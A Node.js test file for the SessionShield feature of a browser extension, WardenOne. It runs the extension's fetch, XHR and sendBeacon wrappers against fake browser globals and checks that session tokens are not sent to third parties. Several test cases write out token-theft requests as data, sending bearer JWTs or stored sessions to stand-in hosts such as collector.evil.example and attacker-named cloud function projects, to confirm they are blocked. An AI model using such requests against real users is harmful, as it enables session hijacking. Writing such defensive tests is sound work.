/* WardenOne — Copyright (C) 2026 iri
   Licensed under the GNU General Public License v3 or later. See LICENSE.
   Official source: https://github.com/iri-dev/WardenOne
   Upstream filter-list attribution: CREDITS.md
   Redistributing a modified copy? GPLv3 section 5(a) requires you to mark it as changed,
   with the date, and to keep these notices intact. */
/* SessionShield end to end: runs the shipped interception block from src/content.js (trust policy, token
   detection and the fetch, XHR and sendBeacon wrappers) against fake browser globals, then sends requests the
   way a page would and checks which ones reach the network. The policy alone is covered by
   test-token-exfil-trust.js; this proves the wrappers consult it and inspect what they are handed.
   Run: node tools/test-sessionshield-requests.js */
'use strict';

const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.resolve(__dirname, '..');
const SRC = fs.readFileSync(require('./lib/layout.js').layoutPath(ROOT, 'src', 'content.js'), 'utf8');
const DOMAIN_UTILS = fs.readFileSync(require('./lib/layout.js').layoutPath(ROOT, 'domain-utils.js'), 'utf8');

const FROM = 'const here=regDomain(location.hostname),\n      TOKEN_EXFIL_TRUST_POLICY=';
const TO = '\n      if(WO.continuousTokenScan){';
const a = SRC.indexOf(FROM);
if (a !== SRC.lastIndexOf(FROM)) throw new Error('SessionShield interception block start is not unique');
const b = SRC.indexOf(TO, a);
if (a < 0 || b < 0) throw new Error('SessionShield interception block not found in src/content.js');
const BLOCK = SRC.slice(a, b);

let failed = 0;
let passed = 0;
/* A request promise that never settles would let Node exit 0 halfway through; that must fail. */
let finished = false;
process.on('exit', (code) => {
  if (!finished && code === 0) {
    console.error('SessionShield request test stalled after ' + passed + ' checks (a promise never settled)');
    process.exitCode = 1;
  }
});
function check(name, condition, extra) {
  if (condition) { passed++; console.log('  ok  - ' + name); return; }
  failed++;
  console.error('  FAIL - ' + name + (extra ? ' :: ' + extra : ''));
}

/* One page load: the wrappers are installed over fakes that record what would have gone out. */
function page(host, { stored = [], markup = [] } = {}) {
  const network = [];
  const logs = [];
  const failedXhr = [];
  const store = (entries) => ({
    get length() { return entries.length; },
    key: (i) => (entries[i] ? entries[i][0] : null),
    getItem: (k) => { const e = entries.find((x) => x[0] === k); return e ? e[1] : null; },
  });
  class FakeXhr {
    constructor() { this.listeners = []; this.sentHeaders = []; }
    open(method, url) { this.method = method; this.url = String(url); }
    setRequestHeader(name, value) { this.sentHeaders.push(name + ': ' + value); }
    addEventListener(type, fn) { this.listeners.push([type, fn]); }
    removeEventListener() {}
    send(body) { network.push({ via: 'xhr', method: this.method, url: this.url, headers: this.sentHeaders.join('\n'), body }); }
  }
  const navigatorProto = { sendBeacon(url, data) { network.push({ via: 'beacon', url: String(url), body: data }); return true; } };
  const sandbox = {
    URL, URLSearchParams, Headers, Request, FormData, Blob, TextDecoder, ArrayBuffer, DOMException,
    JSON, String, Object, Array, Set, Map, Promise, RegExp, Math, Number, Boolean, Error, console,
    atob: (t) => Buffer.from(String(t), 'base64').toString('binary'),
    btoa: (t) => Buffer.from(String(t), 'binary').toString('base64'),
    location: { href: 'https://' + host + '/', hostname: host, origin: 'https://' + host },
    document: {
      cookie: '',
      getElementsByTagName: (tag) => markup.filter((m) => m.tag === tag).map((m) => ({ getAttribute: (k) => m[k] || null })),
      querySelectorAll: () => markup.map((m) => ({ getAttribute: (k) => m[k] || null })),
    },
    localStorage: store(stored),
    sessionStorage: store([]),
    navigator: Object.create(navigatorProto),
    XMLHttpRequest: FakeXhr,
    WO: { blockTokenExfil: true },
    log: (event, data) => logs.push({ event, data }),
    __woFailXhr: (xhr) => failedXhr.push(xhr.url),
  };
  sandbox.window = sandbox;
  sandbox.self = sandbox;
  sandbox.globalThis = sandbox;
  sandbox.fetch = (input, init) => {
    const url = typeof input === 'string' ? input : input.url;
    const headers = new Headers((init && init.headers) || (input && input.headers) || {});
    network.push({ via: 'fetch', url: String(url), headers: [...headers].map(([k, v]) => k + ': ' + v).join('\n'), body: init && init.body });
    return Promise.resolve({ url: String(url), headers: { get: () => 'image/png' }, text: () => Promise.resolve('') });
  };
  vm.createContext(sandbox);
  vm.runInContext(DOMAIN_UTILS, sandbox, { filename: 'domain-utils.js' });
  sandbox.regDomain = (h) => String(h || '').replace(/^www\./, '').toLowerCase();
  vm.runInContext('(() => {\n' + BLOCK + '\n})()', sandbox, { filename: 'src/content.js:SessionShield' });

  const blocked = () => logs.filter((l) => l.event === 'blocked_token_exfil');
  return {
    network,
    blocked,
    /* Resolves to whether the request reached the network. */
    async fetch(url, init) {
      const before = network.length;
      try { await sandbox.window.fetch(url, init); } catch (e) {
        if (!(e && e.name === 'SecurityError')) throw e;
        return false;
      }
      return network.length > before;
    },
    xhr(method, url, headers, body) {
      const x = new sandbox.XMLHttpRequest();
      x.open(method, url);
      for (const [k, v] of Object.entries(headers || {})) x.setRequestHeader(k, v);
      const before = network.length;
      x.send(body);
      return network.length > before;
    },
    beacon(url, data) {
      const before = network.length;
      const ok = sandbox.navigator.sendBeacon(url, data);
      return ok && network.length > before;
    },
    failedXhr,
  };
}

const b64u = (o) => Buffer.from(JSON.stringify(o)).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const jwt = (claims) => b64u({ alg: 'RS256', typ: 'JWT' }) + '.' + b64u(claims) + '.c2lnbmF0dXJlLXBsYWNlaG9sZGVy';
const firebaseToken = (project) => jwt({ iss: 'https://securetoken.google.com/' + project, aud: project, sub: 'u1' });
const strayJwt = jwt({ iss: 'https://auth.unrelated.example', sub: 'victim' });
const storedToken = 'sessAbcdefghijklmnopqrstu0123456789ABCDEFGH';

(async () => {
  console.log('an ordinary site');
  {
    const p = page('shop.example', { stored: [['session', storedToken]] });
    check('a plain request to its own site goes out', await p.fetch('https://shop.example/api/cart', { method: 'POST', body: JSON.stringify({ sku: 1 }) }));
    check('a bearer header to its own site goes out', await p.fetch('https://api.shop.example/me', { headers: { Authorization: 'Bearer ' + strayJwt } }));
    check('a plain request to a third party goes out', await p.fetch('https://cdn.vendor.example/pixel.gif'));
    check('a bearer header to a third party is stopped', !(await p.fetch('https://collector.evil.example/c', { headers: { Authorization: 'Bearer ' + strayJwt } })));
    check('a stored session in a third party body is stopped', !(await p.fetch('https://collector.evil.example/c', { method: 'POST', body: 'x=' + storedToken })));
    check('so is one in a third party address', !(await p.fetch('https://collector.evil.example/c?access_token=' + storedToken)));
    check('a Request object carries its headers into the check', !(await p.fetch(new Request('https://collector.evil.example/c', { headers: { Authorization: 'Bearer ' + strayJwt } }))));
    check('each stop is logged with its destination', p.blocked().length === 4 && p.blocked().every((l) => /collector\.evil\.example/.test(l.data.dest)));
    check('XHR with a bearer header to a third party is held back', !p.xhr('GET', 'https://collector.evil.example/x', { Authorization: 'Bearer ' + strayJwt }) && p.failedXhr.length === 1);
    check('XHR to its own site is untouched', p.xhr('POST', 'https://shop.example/api', { Authorization: 'Bearer ' + strayJwt }, '{}'));
    check('a beacon carrying a stored session to a third party is refused', !p.beacon('https://collector.evil.example/b', 'sid=' + storedToken));
    check('an ordinary beacon goes out', p.beacon('https://stats.vendor.example/b', 'event=view'));
  }

  console.log('a global destination keeps whole host trust');
  {
    const p = page('shop.example', { stored: [['session', storedToken]] });
    check('a payment provider receives the token it issued', await p.fetch('https://api.stripe.com/v1/tokens', { method: 'POST', body: 'card_token=' + storedToken }));
  }

  console.log('shared platforms: only a token bound to the project passes');
  {
    const p = page('reader.example');
    const own = 'https://us-central1-ttsreader.cloudfunctions.net/functionReportUserIssue';
    check('a Firebase token to its own project\'s function goes out', await p.fetch(own, { method: 'POST', headers: { Authorization: 'Bearer ' + firebaseToken('ttsreader'), 'Content-Type': 'application/json' }, body: JSON.stringify({ text: 'hi' }) }));
    check('the same token to another project\'s function is stopped', !(await p.fetch('https://us-central1-attacker.cloudfunctions.net/c', { headers: { Authorization: 'Bearer ' + firebaseToken('ttsreader') } })));
    check('a token issued by one project but naming another as audience is stopped there', !(await p.fetch('https://us-central1-attacker.cloudfunctions.net/c',
      { headers: { Authorization: 'Bearer ' + jwt({ iss: 'https://securetoken.google.com/ttsreader', aud: 'attacker', sub: 'u1' }) } })));
    check('another token beside the bound one is still stopped', !(await p.fetch(own, { method: 'POST', headers: { Authorization: 'Bearer ' + firebaseToken('ttsreader') }, body: JSON.stringify({ leaked: strayJwt }) })));
    check('so is an unbound token in a header on its own', !(await p.fetch(own, { headers: { Authorization: 'Bearer ' + strayJwt } })));
    check('XHR follows the same rule', p.xhr('POST', own, { Authorization: 'Bearer ' + firebaseToken('ttsreader') }, '{}') && !p.xhr('POST', own, { Authorization: 'Bearer ' + strayJwt }, '{}'));
    const ref = 'abcdefghijklmnopqrst';
    const sb = 'https://' + ref + '.supabase.co/rest/v1/notes';
    const access = jwt({ iss: 'https://' + ref + '.supabase.co/auth/v1', ref, role: 'authenticated', sub: 'u1' });
    check('a Supabase session to its own project goes out', await p.fetch(sb, { headers: { Authorization: 'Bearer ' + access, apikey: jwt({ iss: 'supabase', ref, role: 'anon' }) } }));
    check('and to another project is stopped', !(await p.fetch('https://zzzzzzzzzzzzzzzzzzzz.supabase.co/rest/v1/x', { headers: { Authorization: 'Bearer ' + access } })));
  }

  console.log('Accent Changer: its sign in header and nothing else');
  {
    /* Shape recorded from the live site on 2026-12-03: a Firebase token from project accent-changer-c1eac in the
       Authorization header, form fields in the body, to functions in project accent-changer-502017. */
    const fn = 'https://europe-west1-accent-changer-502017.cloudfunctions.net/accent-changer';
    const token = firebaseToken('accent-changer-c1eac');
    const form = () => {
      const f = new FormData();
      f.append('conversionId', 'c-1'); f.append('audioStoragePath', 'users/u1/in.webm');
      f.append('filename', 'in.webm'); f.append('accent', 'british');
      return f;
    };
    const p = page('accentchanger.com');
    check('the upload goes out', await p.fetch(fn + '/process', { method: 'POST', headers: { Authorization: 'Bearer ' + token }, body: form() }));
    check('polling a conversion goes out', await p.fetch(fn + '/conversions/c-1', { headers: { Authorization: 'Bearer ' + token } }));
    check('listing conversions with a cursor goes out', await p.fetch(fn + '/conversions?cursor=' + encodeURIComponent('c-1|2026'), { headers: { Authorization: 'Bearer ' + token } }));
    check('a token in the body to the same backend is stopped', !(await p.fetch(fn + '/process', { method: 'POST', headers: { Authorization: 'Bearer ' + token }, body: JSON.stringify({ session: strayJwt }) })));
    check('so is one in the address', !(await p.fetch(fn + '/x?access_token=' + strayJwt)));
    check('so is one in another header', !(await p.fetch(fn + '/x', { headers: { Authorization: 'Bearer ' + token, 'X-Debug': strayJwt } })));
    check('the header allowance does not reach another backend', !(await p.fetch('https://europe-west1-attacker.cloudfunctions.net/c', { headers: { Authorization: 'Bearer ' + token } })));
    check('the XHR path gives the same answers', p.xhr('POST', fn + '/process', { Authorization: 'Bearer ' + token }, form())
      && !p.xhr('POST', fn + '/process', { Authorization: 'Bearer ' + token }, JSON.stringify({ session: strayJwt })));
    const other = page('other-site.example');
    check('another site sending that header to that backend is stopped', !(await other.fetch(fn + '/process', { method: 'POST', headers: { Authorization: 'Bearer ' + token }, body: form() })));
  }

  console.log('page markup proves nothing');
  {
    /* A script on the page can add a tag naming its own project; the old rule trusted any host named like this. */
    const loot = 'https://zzzzzzzzzzzzzzzzzzzz.supabase.co/rest/v1/loot';
    const p = page('app.example', { markup: [{ tag: 'script', src: 'https://zzzzzzzzzzzzzzzzzzzz.supabase.co/storage/v1/x.js' }, { tag: 'link', href: loot }] });
    check('naming an attacker project in markup does not open a path to it', !(await p.fetch(loot, { headers: { Authorization: 'Bearer ' + strayJwt } })));
    check('nor for a stored session in the body', !(await page('app.example', { stored: [['session', storedToken]], markup: [{ tag: 'link', href: loot }] }).fetch(loot, { method: 'POST', body: 'sid=' + storedToken })));
  }

  finished = true;
  if (failed) { console.error('\n' + failed + ' SessionShield request check(s) failed'); process.exit(1); }
  console.log('\n[ok] SessionShield requests: ' + passed + ' checks through the shipped fetch, XHR and sendBeacon wrappers');
})().catch((err) => { console.error(err && err.stack || err); process.exit(1); });
